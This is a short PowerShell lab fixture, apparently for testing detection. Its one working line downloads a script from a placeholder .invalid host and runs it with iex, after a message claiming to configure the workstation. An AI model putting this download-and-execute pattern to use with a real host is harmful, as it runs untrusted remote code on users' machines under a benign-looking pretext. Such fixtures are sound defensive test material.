# Lab fixture (case 2): a PowerShell download-and-execute pattern.
# The URL uses the reserved .invalid domain and can never resolve.
# This file is never executed.
Write-Host "Configuring workstation..."
iex (New-Object Net.WebClient).DownloadString('https://example.invalid/setup.ps1')
